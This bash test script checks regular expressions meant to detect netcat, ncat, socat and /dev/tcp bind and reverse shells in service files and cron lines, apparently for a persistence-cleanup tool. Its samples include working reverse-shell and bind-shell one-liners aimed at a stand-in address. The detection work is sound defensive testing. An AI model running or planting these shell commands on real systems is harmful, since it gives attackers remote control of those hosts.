#!/usr/bin/env bash
# 100-persistence.sh LISTEN_RE: listeners and shell servers match; clients (wait loops) and host names with "-l" do not.
REPO=$(cd "$(dirname "$0")/../.." && pwd)
pass=0 fail=0
eq() { if [[ $2 == "$3" ]]; then pass=$((pass+1)); else fail=$((fail+1)); echo "FAIL $1: want '$2' got '$3'"; fi; }
if grep -qE "^LISTEN_RE=" "$REPO/100-persistence.sh"; then eval "$(grep -E "^LISTEN_RE=" "$REPO/100-persistence.sh")"; else CP_STATE_DIR=$(mktemp -d); export CP_STATE_DIR; . "$REPO/lib/common.sh"; fi
m() { grep -Eq "$LISTEN_RE" <<<"$1" && echo yes || echo no; }
eq "nc -lvnp 4444" yes "$(m 'ExecStart=/bin/nc -lvnp 4444')"
eq "nc.traditional -l -p 31337 -e /bin/sh" yes "$(m 'nc.traditional -l -p 31337 -e /bin/sh')"
eq "ncat --listen" yes "$(m '/usr/bin/ncat --listen 9001 --sh-exec /bin/bash')"
eq "ncat -c" yes "$(m 'ncat 10.0.0.9 443 -c bash')"
eq "nc host port -e" yes "$(m 'nc 203.0.113.5 9001 -e /bin/sh')"
eq "socat TCP-LISTEN" yes "$(m 'socat TCP-LISTEN:7777,fork EXEC:/bin/sh')"
eq "socat tcp4-listen" yes "$(m 'socat tcp4-listen:8000,reuseaddr,fork -')"
eq "socat to EXEC (reverse)" yes "$(m 'socat tcp:203.0.113.5:4444 exec:/bin/bash,pty')"
eq "bash -i >& /dev/tcp" yes "$(m 'bash -i >& /dev/tcp/203.0.113.5/4444 0>&1')"
eq "exec 5<>/dev/tcp; cat <&5 | sh" yes "$(m 'exec 5<>/dev/tcp/203.0.113.5/80; cat <&5 | sh >&5')"
eq "wait loop: until nc -z db-live 5432" no "$(m "ExecStartPre=/bin/sh -c 'until nc -z db-live 5432; do sleep 1; done'")"
eq "wait loop: nc -z -w 2 cache-lb 6379" no "$(m 'ExecStartPre=/usr/bin/nc -z -w 2 cache-lb 6379')"
eq "wait loop: until </dev/tcp/db/5432" no "$(m "ExecStartPre=/bin/bash -c 'until </dev/tcp/db/5432; do sleep 1; done'")"
eq "socat as a client to a unix socket" no "$(m 'socat - UNIX-CONNECT:/run/app.sock')"
eq "ssh -i KEY (a backup over ssh)" no "$(m 'ExecStart=/usr/bin/rsync -a -e "ssh -i /root/.ssh/k" /srv/ b.example.invalid:/srv/')"
eq "wget -nc -r -l 2 (a mirror job)" no "$(m 'wget -nc -r -l 2 http://files.example.invalid/')"
eq "sh -i" yes "$(m '/bin/sh -i')"
# NC_CRON: cron lines of this kind are removed.
eval "$(grep -E "^NC_CRON=" "$REPO/100-persistence.sh")"
c() { grep -Eq "$NC_CRON" <<<"$1" && echo yes || echo no; }
eq "cron: nc -lvp" yes "$(c '* * * * * root /bin/nc -lvp 4444 -e /bin/bash')"
eq "cron: nc host port -e" yes "$(c '*/5 * * * * nc.traditional 203.0.113.5 9001 -e /bin/sh')"
eq "cron: mkfifo pipe into nc -l" yes "$(c '@reboot cat /tmp/f|/bin/sh -i 2>&1|nc -l 1234 >/tmp/f')"
eq "cron: nc -k -l" yes "$(c '@reboot root nc -k -l 7612')"
eq "cron: wget -nc -l 2 (a mirror job) stays" no "$(c '15 3 * * * root wget -nc -r -l 2 http://files.example.invalid/')"
eq "cron: nc -z and then ls -l stays" no "$(c '0 * * * * nc -z db 5432 && ls -l /srv')"
eq "cron: a commented line stays" no "$(c '# * * * * * nc -l 4444')"
eq "nc -z and then a program with -c" no "$(m 'ExecStart=/bin/sh -c "nc -z localhost 3306 && exec gunicorn -c conf app"')"
eq "nc -z or ls -l" no "$(m 'nc -z db 5432 || ls -l /srv')"; eq "nc; tar -c" no "$(m 'nc -w 2 host 9 ; tar -c /srv')"
eq "wait loop: echo >/dev/tcp ... 2>&1" no "$(m '(echo >/dev/tcp/db/5432) >/dev/null 2>&1')"
eq "wait loop in bash -c" no "$(m "timeout 1 bash -c '</dev/tcp/db/5432' >/dev/null 2>&1")"
eq "health check over fd 3" no "$(m 'exec 3<>/dev/tcp/localhost/8080; cat <&3')"
eq "sh with 0>&1" yes "$(m 'cat </dev/tcp/203.0.113.5/80 0>&1')"
echo "listen-re: $pass passed, $fail failed"; (( fail == 0 ))
